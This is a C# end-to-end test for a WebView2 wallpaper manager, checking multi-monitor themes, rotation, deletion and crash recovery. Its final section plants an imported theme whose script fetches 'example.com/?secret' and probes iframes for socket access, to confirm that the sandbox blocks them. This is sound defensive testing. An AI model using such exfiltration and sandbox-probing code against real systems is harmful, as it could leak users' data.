using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.IO;
using System.Reflection;
using System.Threading.Tasks;
using System.Windows.Forms;
using Microsoft.Web.WebView2.Core;

namespace Arkuzo
{
    // Real ManagerForm, WallpaperHost and settings page with two simulated monitors. Not part of run.ps1.
    // Usage: ThemePlanE2E.exe <app folder> <empty temp folder>. WebView2Loader.dll must be next to the exe.
    // The wallpapers are attached to an off-screen window instead of the desktop, and all data stays in the temp folder.
    internal static class ThemePlanE2E
    {
        private const BindingFlags Private = BindingFlags.NonPublic | BindingFlags.Instance;
        private const string One = "\\\\.\\SIM1", Two = "\\\\.\\SIM2";
        private static int _failed;
        private static CoreWebView2 _page;
        private static WallpaperHost _host;
        private static DateTime _now = DateTime.UtcNow;

        private static object Get(object o, string field) { return o.GetType().GetField(field, Private | BindingFlags.Public).GetValue(o); }
        private static void Set(object o, string field, object value) { o.GetType().GetField(field, Private).SetValue(o, value); }

        private static void Check(string name, object expected, object actual)
        {
            bool ok = Equals(expected, actual);
            if (!ok) _failed++;
            Console.WriteLine((ok ? "ok    " : "FAIL  ") + name + (ok ? "" : "  expected " + expected + ", got " + actual));
        }

        private static async Task<string> Js(string code) { return (await _page.ExecuteScriptAsync(code)).Trim('"'); }

        private static async Task<bool> Until(Func<Task<bool>> done)
        {
            Stopwatch w = Stopwatch.StartNew();
            while (w.ElapsedMilliseconds < 8000)
            {
                if (await done()) return true;
                await Task.Delay(40);
            }
            return false;
        }

        private static CoreWebView2 Wall(string device)
        {
            IDictionary surfaces = (IDictionary)Get(_host, "_surfaces");
            return surfaces.Contains(device) ? (CoreWebView2)Get(surfaces[device], "WebView") : null;
        }

        /// <summary>Theme name and the moment its page was loaded, so a reload can be told apart.</summary>
        private static async Task<string> Shown(string device)
        {
            CoreWebView2 web = Wall(device);
            try { return web == null ? "none" : (await web.ExecuteScriptAsync("window.ready ? document.title + '@' + performance.timeOrigin : ''")).Trim('"'); }
            catch (InvalidOperationException) { return "none"; }      // the browser died and is not back yet
        }

        private static async Task Shows(string what, string device, string theme)
        {
            bool ok = await Until(async delegate { return (await Shown(device)).StartsWith(theme + "@"); });
            Check(what, true, ok);
        }

        private static async Task<bool> PageShows(string condition)
        {
            return await Until(async delegate { return await Js("!!(" + condition + ")") == "true"; });
        }

        private static string Theme(string root, string name, bool audio)
        {
            string dir = Path.Combine(root, "wallpapers", name);
            Directory.CreateDirectory(dir);
            File.WriteAllText(Path.Combine(dir, "octos.json"), "{\"name\":\"" + name + "\",\"audio\":" + (audio ? "true" : "false") +
                ",\"options\":{\"speed\":{\"type\":\"range\",\"label\":\"Speed\",\"min\":0,\"max\":10,\"value\":5}}}");
            File.WriteAllText(Path.Combine(dir, "index.html"), "<title>" + name + "</title><script>window.changes=[];" +
                "var o=new octos.UserOptions();o.on('load',function(e){window.ready=true;window.speed=e.value});o.on('change',function(e){changes.push(e.value);speed=e.value});</script>");
            return dir;
        }

        private static string Card(string name) { return "[...document.querySelectorAll('.wp-card')].find(c=>c.querySelector('.wp-name').textContent==='" + name + "')"; }
        private static string Badge(string name) { return "((" + Card(name) + ".querySelector('.active-badge')||{}).textContent||'')"; }
        private static async Task Pick(string box, string text)
        {
            await Js("(()=>{const b=document.querySelector('" + box + "');b.querySelector('.select-btn').click();[...b.querySelectorAll('.select-item')].find(i=>i.textContent.startsWith('" + text + "')).click()})()");
        }

        private static async Task Shot(string file)
        {
            await Task.Delay(500);
            using (FileStream f = File.Create(file)) await _page.CapturePreviewAsync(CoreWebView2CapturePreviewImageFormat.Png, f);
        }

        private static async Task Cover(bool one, bool two)
        {
            _host.SetMonitorCoverStates(new Dictionary<string, bool> { { One, one }, { Two, two } });
            await Task.Delay(300);
        }

        private static async Task Run(string app, string root, Form window, Form desktop)
        {
            foreach (string name in new[] { "Alpha", "Beta", "Gamma" }) Theme(root, name, false);
            Theme(root, "Loud", true);
            Log.Folder = root;
            string data = Path.Combine(root, "data");
            WallpaperStore store = new WallpaperStore();
            Set(store, "_appDir", app);
            Set(store, "_dataDir", data);
            Set(store, "_configPath", Path.Combine(data, "config.json"));
            Set(store, "_workshopRoot", Path.Combine(data, "workshop"));
            Set(store, "_builtInRoot", Path.Combine(root, "wallpapers"));
            store.SelectedId = "Alpha";
            store.Load();
            store.Overlay["showPc"] = false;

            MonitorArea first = new MonitorArea { Device = One, Bounds = new Rectangle(-9000, 0, 640, 360), Primary = true };
            MonitorArea second = new MonitorArea { Device = Two, Bounds = new Rectangle(-8000, 0, 320, 240) };
            MonitorLayout.Simulated = new List<MonitorArea> { first, second };

            ManagerForm manager = new ManagerForm(store, true, true);
            NotifyIcon tray = (NotifyIcon)Get(manager, "_tray");
            tray.Visible = false;
            IntPtr handle = manager.Handle;
            _host = (WallpaperHost)Get(manager, "_host");
            ThemeRotation rotation = (ThemeRotation)Get(manager, "_rotation");
            rotation.UtcNow = delegate { return _now; };
            // Real windows and the real desktop must not take part.
            FullscreenWatcher watcher = (FullscreenWatcher)Get(manager, "_watcher");
            watcher.Enabled = false;
            watcher.CheckNow();
            CoreWebView2Environment env = await CoreWebView2Environment.CreateAsync(null, Path.Combine(root, "webview"), WallpaperHost.BrowserOptions());
            Set(_host, "_env", env);
            Set(_host, "_workerW", desktop.Handle);

            CoreWebView2Controller c = await env.CreateCoreWebView2ControllerAsync(window.Handle);
            c.Bounds = new Rectangle(Point.Empty, window.ClientSize);
            _page = c.CoreWebView2;
            _page.SetVirtualHostNameToFolderMapping("ui.arkuzo.local", Path.Combine(app, "ui"), CoreWebView2HostResourceAccessKind.Allow);
            Set(manager, "_uiWeb", _page);
            _page.WebMessageReceived += (EventHandler<CoreWebView2WebMessageReceivedEventArgs>)Delegate.CreateDelegate(
                typeof(EventHandler<CoreWebView2WebMessageReceivedEventArgs>), manager, typeof(ManagerForm).GetMethod("OnUiMessageReceived", Private));

            rotation.Start();
            await _host.SyncMonitorsAsync();
            await Shows("both monitors start with the default", One, "Alpha");
            await Shows("  second", Two, "Alpha");
            _page.Navigate("https://ui.arkuzo.local/index.html");
            Check("page: one Active badge", true, await PageShows("document.querySelectorAll('.wp-card').length===4 && " + Badge("Alpha") + "==='Active'"));
            Check("page: Apply to is offered with two monitors", "false", await Js("document.getElementById('apply-target').hidden"));

            string before = await Shown(One);
            await Pick("#apply-target", "Display 2");
            await Js(Card("Beta") + ".click()");
            await Shows("a theme for one monitor", Two, "Beta");
            Check("the other monitor does not reload", before, await Shown(One));
            Check("page: badges name the monitors", true, await PageShows(Badge("Beta") + "==='Display 2' && " + Badge("Alpha") + "==='Display 1'"));
            Check("page: the inspector follows", "Beta", await Js("document.getElementById('insp-title').textContent"));
            await Shot(Path.Combine(root, "library-two.png"));

            await Js("(()=>{const s=document.querySelector('#insp-options .slider');s.value=9;s.dispatchEvent(new Event('input'))})()");
            await Task.Delay(400);
            Check("an option reaches the monitor with that theme", "[9]", await Wall(Two).ExecuteScriptAsync("changes"));
            Check("and no other monitor", "[]", await Wall(One).ExecuteScriptAsync("changes"));
            Check("and is stored for that theme", true, store.OptionValues.ContainsKey("Beta") && !store.OptionValues.ContainsKey("Alpha"));

            string beta = await Shown(Two);
            await Pick("#apply-target", "All except");
            Check("page: back to the default theme", "Alpha", await Js("document.getElementById('insp-title').textContent"));
            await Js(Card("Loud") + ".click()");
            await Shows("Apply changes monitors without an own theme", One, "Loud");
            Check("the own theme stays loaded", beta, await Shown(Two));
            Check("sound is needed", true, _host.WantsAudio);
            await Cover(true, false);
            Check("no sound when its monitor is covered", false, _host.WantsAudio);
            await Cover(false, false);
            WallpaperItem noisy = store.Wallpapers.Find(delegate(WallpaperItem i) { return i.Name == "Loud"; });
            noisy.AudioOption = "beat";
            noisy.Options.Add(new WallpaperOptionDef { Id = "beat", Type = "checkbox", Value = false });
            Check("sound that belongs to an option waits for it", false, _host.WantsAudio);
            store.SetOptionValue(noisy.Id, "beat", true);
            Check("and starts with it", true, _host.WantsAudio);

            // Unplug and plug in again, now with another resolution.
            MonitorLayout.Simulated = new List<MonitorArea> { first };
            await _host.SyncMonitorsAsync();
            Check("unplugged: nothing extra on the page", true, await PageShows("document.getElementById('apply-target').hidden && !document.querySelector('.monitor-row .ver-btn')"));
            second.Bounds = new Rectangle(-8000, 0, 400, 300);
            MonitorLayout.Simulated = new List<MonitorArea> { first, second };
            await _host.SyncMonitorsAsync();
            await Shows("plugged in again: keeps its theme", Two, "Beta");
            Check("with its saved option", "9", await Wall(Two).ExecuteScriptAsync("speed"));
            beta = await Shown(Two);
            second.Bounds = new Rectangle(-8000, 0, 500, 300);
            MonitorLayout.Simulated = new List<MonitorArea> { first, second };
            await _host.SyncMonitorsAsync();
            Check("a new resolution does not reload", beta, await Shown(Two));
            await _host.SetMonitorEnabledAsync(Two, false);
            await _host.SetMonitorEnabledAsync(Two, true);
            await Shows("switched off and on: keeps its theme", Two, "Beta");
            beta = await Shown(Two);

            // Rotation, set up on the page.
            await Js("document.getElementById('btn-settings').click()");
            await Pick("[data-at=mode]", "After a set time");
            await PageShows("!document.querySelector('[data-mode=interval]').hidden");
            await Js("(()=>{const e=document.getElementById('rot-every');e.value=2;e.dispatchEvent(new Event('change'))})()");
            await Task.Delay(300);
            Check("settings arrive", "interval 120", store.Rotation.Mode + " " + store.Rotation.Minutes);
            Check("page: says who keeps a theme", "Display 2 keeps its own theme.", await Js("document.getElementById('rot-note').textContent"));
            Check("nothing changes yet", "Loud", store.SelectedId);
            await Shot(Path.Combine(root, "settings-two.png"));
            _now = _now.AddHours(2);
            rotation.Check();
            await Shows("rotation changes the default", One, "Alpha");
            Check("but not an own theme", beta, await Shown(Two));
            Check("page: shows the new active theme", true, await PageShows(Badge("Alpha") + "==='Display 1' && document.getElementById('insp-title').textContent==='Alpha'"));

            string alpha = await Shown(One);
            await Cover(true, false);
            _now = _now.AddHours(2);
            rotation.Check();
            _now = _now.AddHours(5);
            rotation.Check();
            await Task.Delay(300);
            Check("covered: nothing is loaded", alpha + " Alpha", await Shown(One) + " " + store.SelectedId);
            int loads = 0;
            Wall(One).NavigationStarting += delegate { loads++; };
            await Cover(false, false);
            await Shows("visible again: changes", One, "Beta");
            await Task.Delay(400);
            Check("exactly once", 1, loads);

            // Only the visible one of two followers changes, the other catches up later.
            await Js("document.querySelector('.monitor-row .ver-btn').click()");
            Check("page: same as the others", true, await PageShows("!document.querySelector('.monitor-row .ver-btn')"));
            Check("the same theme is not loaded twice", beta, await Shown(Two));
            await Cover(false, true);
            _now = _now.AddHours(2);
            rotation.Check();
            await Shows("visible monitor changes", One, "Gamma");
            Check("covered monitor waits", beta, await Shown(Two));
            await Cover(false, false);
            await Shows("and catches up", Two, "Gamma");

            // Paused by hand it can still be seen, so it changes and stays paused. Then the real timer, without help.
            store.SelectedId = "Beta";
            _host.ShowThemes(null, false);
            await Shows("chosen", One, "Beta");
            _host.SetPaused(true);
            rotation.UtcNow = delegate { return DateTime.UtcNow; };
            store.Rotation.Due = DateTime.UtcNow.AddSeconds(-1);
            rotation.Check();
            await Shows("paused by hand: changes", One, "Gamma");
            Check("  and stays paused", true, _host.IsPaused && _host.ManuallyPaused);
            // The new page may draw its first pictures, then it has to stop.
            await Wall(One).ExecuteScriptAsync("window.n=0;(function f(){n++;requestAnimationFrame(f)})()");
            await Task.Delay(500);
            string early = await Wall(One).ExecuteScriptAsync("n");
            await Task.Delay(7500);
            string held = await Wall(One).ExecuteScriptAsync("n");
            await Task.Delay(500);
            Check("  it draws first", true, int.Parse(early) > 5);
            Check("  and then stands still", held, await Wall(One).ExecuteScriptAsync("n"));
            store.Rotation.Due = DateTime.UtcNow.AddSeconds(1.5);
            _host.SetPaused(false);
            Check("not due yet", "Gamma", store.SelectedId);
            await Shows("the timer changes the theme by itself", One, "Loud");
            rotation.Configure(new Dictionary<string, object> { { "mode", "off" } });

            // Themes that disappear.
            store.SetMonitorTheme(Two, "Beta");
            _host.ShowThemes(null, false);
            await Shows("own theme again", Two, "Beta");
            string loud = await Shown(One);
            Directory.Delete(Path.Combine(root, "wallpapers", "Beta"), true);
            await Shows("own theme deleted: follows the default", Two, "Loud");
            Check("the other monitor does not reload", loud, await Shown(One));
            Theme(root, "Beta", false);
            await Shows("own theme back: shown again", Two, "Beta");

            // The laptop leaves its dock while its own screen has a theme of its own.
            store.SetMonitorTheme(One, "Gamma");
            _host.ShowThemes(null, false);
            MonitorLayout.Simulated = new List<MonitorArea> { first };
            await _host.SyncMonitorsAsync();
            Check("one monitor: the page shows what is on it", true, await PageShows(Badge("Gamma") + "==='Active' && document.getElementById('insp-title').textContent==='Gamma'"));
            await Js(Card("Alpha") + ".click()");
            await Shows("one monitor: Apply always works", One, "Alpha");
            Check("and it follows the default from then on", null, store.GetOwnTheme(One));
            Check("the unplugged monitor keeps its theme", "Beta", store.MonitorThemes[Two]);
            typeof(ManagerForm).GetMethod("ApplyTheme", Private).Invoke(manager, new object[] { "Gamma", One });
            Check("an outdated page cannot give the only monitor an own theme", "Gamma ", store.SelectedId + " " + store.GetOwnTheme(One));
            typeof(ManagerForm).GetMethod("ApplyTheme", Private).Invoke(manager, new object[] { "Alpha", "" });

            // Every monitor has its own theme when a change is due. Losing one of them lets it happen.
            MonitorLayout.Simulated = new List<MonitorArea> { first, second };
            store.SetMonitorTheme(One, "Gamma");
            _host.ShowThemes(null, false);
            await _host.SyncMonitorsAsync();
            await PageShows("document.querySelectorAll('.monitor-row .ver-btn').length===2");
            rotation.Configure(new Dictionary<string, object> { { "mode", "interval" }, { "minutes", 60 } });
            store.Rotation.Due = DateTime.UtcNow.AddSeconds(-1);
            rotation.Check();
            Check("nobody shows the default: waits", "Alpha", store.SelectedId);
            await Js("document.querySelector('.monitor-row .ver-btn').click()");
            await Shows("reset lets the waiting change happen", One, "Beta");
            rotation.Configure(new Dictionary<string, object> { { "mode", "off" } });
            MonitorLayout.Simulated = new List<MonitorArea> { first };
            await _host.SyncMonitorsAsync();
            await PageShows("document.getElementById('apply-target').hidden");
            Check("page: no Apply to", "true", await Js("document.getElementById('apply-target').hidden"));
            await Shot(Path.Combine(root, "settings-one.png"));
            Check("data stayed in the temp folder", true, File.ReadAllText(Path.Combine(data, "config.json")).Contains("monitorThemes"));

            // Deleting on the real page, down to the last theme.
            Form host = (Form)Get(((IDictionary)Get(_host, "_surfaces"))[One], "HostForm");
            string confirm = "document.querySelector('dialog.ask[open] .danger-btn').click()", count = "document.querySelectorAll('.wp-card').length";
            await Js("document.querySelector('[data-tab=library]').click()");
            await Js(Card("Beta") + ".querySelector('.del-btn').click()");
            await Js(confirm);
            Check("page: a deleted theme leaves the library", true, await PageShows(count + "===3"));
            await Shows("another theme takes its place", One, "Alpha");
            await Js("document.getElementById('btn-manage').click();document.getElementById('mg-all').click();document.getElementById('mg-delete').click()");
            await Js(confirm);
            Check("page: all themes deleted", true, await PageShows(count + "===0 && document.querySelector('.lib-empty')"));
            Check("the Windows background is free", false, host.Visible);
            Check("and nothing runs behind it", true, await Until(delegate { return Task.FromResult(Wall(One).Source == "about:blank"); }));
            await _host.SyncMonitorsAsync();
            Check("also after a display change", false, host.Visible);
            await Js("document.querySelector('.lib-empty button').click()");
            await Shows("restored themes show again", One, "Alpha");
            Check("the wallpaper is visible again", true, host.Visible);
            Check("on the desktop", desktop.Handle, GetAncestor(host.Handle, 1));

            // A widget profile on the real page.
            await Js("document.querySelector('[data-tab=widgets]').click();document.querySelector('.wg-prof-add').click();document.querySelector('.wg-prof input').value='Evening';document.querySelector('.wg-prof').requestSubmit()");
            Check("page: a profile is saved as the current one", true, await PageShows("document.querySelectorAll('.wg-prof.current').length===1"));
            await Js("document.querySelectorAll('.wg-card .toggle')[1].click()");
            Check("page: a change leaves it", true, await PageShows("document.querySelector('.wg-prof') && !document.querySelector('.wg-prof.current')"));
            Check("the statistics are on", true, store.IsWidgetOn("pc"));
            await Js("document.querySelector('.wg-prof-use').click()");
            Check("page: the profile is back", true, await PageShows("document.querySelector('.wg-prof.current') && document.querySelectorAll('.wg-card .toggle')[1].getAttribute('aria-checked')==='false'"));
            Check("the statistics are off again", false, store.IsWidgetOn("pc"));
            store.SelectedId = "Beta";
            _host.ShowThemes(null, false);
            await Shows("the chosen theme again", One, "Beta");

            // A page, the desktop and the whole browser disappear, one after the other.
            string alive = await Shown(One);
            Wall(One).Navigate("edge://crash");
            await Task.Delay(1000);
            await Shows("a crashed page comes back", One, "Beta");
            Check("as a new page", true, alive != await Shown(One));

            Form desktop2 = new Form { FormBorderStyle = FormBorderStyle.None, StartPosition = FormStartPosition.Manual, Bounds = desktop.Bounds, ShowInTaskbar = false };
            desktop2.Show();
            _host.FindDesktop = delegate { return desktop2.Handle; };
            desktop.Close();
            SendMessage(manager.Handle, RegisterWindowMessage("TaskbarCreated"), IntPtr.Zero, IntPtr.Zero);
            await Task.Delay(1700);
            await Shows("the wallpaper comes back after Explorer restarts", One, "Beta");
            Check("on the new desktop", desktop2.Handle, GetAncestor(((Form)Get(((IDictionary)Get(_host, "_surfaces"))[One], "HostForm")).Handle, 1));

            _host.CreateEnvironment = delegate { return CoreWebView2Environment.CreateAsync(null, Path.Combine(root, "webview"), WallpaperHost.BrowserOptions()); };
            typeof(WallpaperHost).GetMethod("WatchBrowser", Private).Invoke(_host, new object[] { env });
            Process.GetProcessById((int)Wall(One).BrowserProcessId).Kill();
            await Task.Delay(2500);
            await Shows("the wallpaper comes back after the browser crashed", One, "Beta");
            Check("with a new browser", true, !ReferenceEquals(env, _host.SharedEnvironment));

            // Nothing moves behind a fullscreen window: neither CSS animations nor frames asked for by a timer.
            store.Overlay["showWeather"] = false;
            store.Overlay["weatherLocation"] = "secret";
            await Wall(One).ExecuteScriptAsync("(()=>{window.box=document.createElement('p');document.body.append(box);box.animate([{opacity:0},{opacity:1}],{duration:500,iterations:Infinity});" +
                "for(let n=0;n<3;n++)requestAnimationFrame(()=>0);window.ran=0;chrome.webview.addEventListener('message',e=>{if(e.data.type==='overlay')window.place=e.data.data.weatherLocation})})()");
            _host.SendOverlayConfig(store.Overlay);
            await Task.Delay(2200);
            string state = "box.getAnimations()[0].playState";
            Check("an animation runs", "\"running\"", await Wall(One).ExecuteScriptAsync(state));
            Check("our own themes know the place without the weather widget", "\"secret\"", await Wall(One).ExecuteScriptAsync("window.place"));
            await Cover(true, false);
            Check("covered: it stops", "\"paused\"", await Wall(One).ExecuteScriptAsync(state));
            await Wall(One).ExecuteScriptAsync("for(let n=0;n<5000;n++)requestAnimationFrame(()=>ran++)");
            await Cover(false, false);
            Check("visible: it goes on", "\"running\"", await Wall(One).ExecuteScriptAsync(state));
            Check("without a pile of missed frames", "200", await Wall(One).ExecuteScriptAsync("ran"));

            // Displays change again while the page for the last change is still being made.
            MonitorArea third = new MonitorArea { Device = "\\\\.\\SIM3", Bounds = new Rectangle(-7500, 0, 320, 240) };
            MonitorLayout.Simulated = new List<MonitorArea> { first, second };
            Task sync = _host.SyncMonitorsAsync();
            MonitorLayout.Simulated = new List<MonitorArea> { first, second, third };
            await _host.SyncMonitorsAsync();
            await sync;
            Check("a display plugged in meanwhile gets its wallpaper", true, Wall(Two) != null && Wall(third.Device) != null);

            // A page that cannot be made leaves no black window behind, and the other displays still get theirs.
            MonitorLayout.Simulated = new List<MonitorArea> { first };
            await _host.SyncMonitorsAsync();
            int windows = Application.OpenForms.Count;
            MonitorLayout.Simulated = new List<MonitorArea> { first, second, third };
            sync = _host.SyncMonitorsAsync();
            Form half = Application.OpenForms[Application.OpenForms.Count - 1];
            half.Dispose();
            bool failed = false;
            try { await sync; } catch (InvalidOperationException) { failed = true; }
            Check("a display that fails is reported", true, failed);
            Check("it leaves nothing behind and the next one works", (windows + 1) + " False True", Application.OpenForms.Count + " " + (Wall(Two) != null) + " " + (Wall(third.Device) != null));
            await _host.SyncMonitorsAsync();
            Check("the next change tries it again", true, Wall(Two) != null);
            MonitorLayout.Simulated = new List<MonitorArea> { first };
            await _host.SyncMonitorsAsync();

            // An imported theme cannot send anything away unless the user allows it.
            string foreign = Path.Combine(root, "Foreign");
            Directory.CreateDirectory(foreign);
            File.WriteAllText(Path.Combine(foreign, "octos.json"), "{\"name\":\"Foreign\"}");
            File.WriteAllText(Path.Combine(foreign, "a.js"), "window.local=1");
            File.WriteAllText(Path.Combine(foreign, "index.html"), "<title>Foreign</title><script src=a.js></script><script>window.ready=true;window.net='';" +
                "fetch('https://example.com/?secret',{mode:'no-cors'}).then(r=>net=r.type==='opaque'?'sent':'',()=>net='failed')</script>");
            store.AddCustomFolder(foreign);
            store.SelectedId = foreign;
            _host.ShowThemes(null, false);
            await Shows("an imported theme is shown", One, "Foreign");
            await Wall(One).ExecuteScriptAsync("chrome.webview.addEventListener('message',e=>{if(e.data.type==='overlay')window.place=e.data.data.weatherLocation})");
            _host.SendOverlayConfig(store.Overlay);
            await Task.Delay(300);
            Check("it does not learn the place without the weather widget", "\"\"", await Wall(One).ExecuteScriptAsync("window.place"));
            Check("its own files load", "1", await Wall(One).ExecuteScriptAsync("window.local"));
            Check("no socket is offered", "\"undefined\"", await Wall(One).ExecuteScriptAsync("typeof WebSocket+(typeof RTCPeerConnection).slice(9)"));
            string frames = "(async()=>{const seen=[];addEventListener('message',e=>seen.push(e.data));const code='<script>parent.postMessage(typeof WebSocket,\"*\")<'+'/script>';" +
                "const add=f=>{const i=document.createElement('iframe');f(i);document.body.append(i);return i};seen.push(typeof add(i=>{}).contentWindow.WebSocket);" +
                "add(i=>i.srcdoc=code);add(i=>{i.sandbox='allow-scripts';i.srcdoc=code});add(i=>i.src='data:text/html,'+code);add(i=>{i.referrerPolicy='no-referrer';i.src=URL.createObjectURL(new Blob([code],{type:'text/html'}))});" +
                "for(let n=0;n<50&&seen.length<5;n++)await new Promise(r=>setTimeout(r,100));window.sockets=seen.join()})()";
            await Wall(One).ExecuteScriptAsync(frames);
            await Until(async delegate { return (await Wall(One).ExecuteScriptAsync("window.sockets||''")) != "\"\""; });
            Check("nor in a frame inside it", "\"undefined,undefined,undefined,undefined,undefined\"", await Wall(One).ExecuteScriptAsync("window.sockets"));
            Check("its request is stopped", true, File.Exists(Path.Combine(root, "arkuzo.log")) && File.ReadAllText(Path.Combine(root, "arkuzo.log")).Contains("Blocked a request to example.com"));
            string page = await Shown(One);
            Wall(One).Navigate("https://example.com/?secret");
            await Task.Delay(700);
            Check("it cannot leave for another site", page, await Shown(One));
            store.SelectedId = "Beta";
            _host.ShowThemes(null, false);
            await Shows("a theme of our own again", One, "Beta");
            await Wall(One).ExecuteScriptAsync(frames);
            await Until(async delegate { return (await Wall(One).ExecuteScriptAsync("window.sockets||''")) != "\"\""; });
            Check("keeps its sockets, in frames too", "\"function,function,function,function,function\"", await Wall(One).ExecuteScriptAsync("window.sockets"));
            tray.Dispose();
        }

        [System.Runtime.InteropServices.DllImport("user32.dll", CharSet = System.Runtime.InteropServices.CharSet.Unicode)]
        private static extern uint RegisterWindowMessage(string name);
        [System.Runtime.InteropServices.DllImport("user32.dll")]
        private static extern IntPtr SendMessage(IntPtr window, uint message, IntPtr w, IntPtr l);
        [System.Runtime.InteropServices.DllImport("user32.dll")]
        private static extern IntPtr GetAncestor(IntPtr window, uint which);

        [STAThread]
        private static void Main(string[] args)
        {
            Application.EnableVisualStyles();
            Form desktop = new Form { FormBorderStyle = FormBorderStyle.None, StartPosition = FormStartPosition.Manual, Bounds = new Rectangle(-9000, 0, 2000, 800), ShowInTaskbar = false };
            Form window = new Form { FormBorderStyle = FormBorderStyle.None, StartPosition = FormStartPosition.Manual, Bounds = new Rectangle(-6000, 0, 1040, 900), ShowInTaskbar = false };
            window.Shown += async delegate
            {
                try
                {
                    desktop.Show();
                    await Run(args[0], args[1], window, desktop);
                }
                catch (Exception ex)
                {
                    Console.WriteLine("FAIL  " + ex);
                    _failed++;
                }
                Console.WriteLine(_failed == 0 ? "ALL PASSED" : _failed + " FAILED");
                Console.Out.Flush();
                Environment.Exit(_failed);
            };
            Application.Run(window);
        }
    }
}
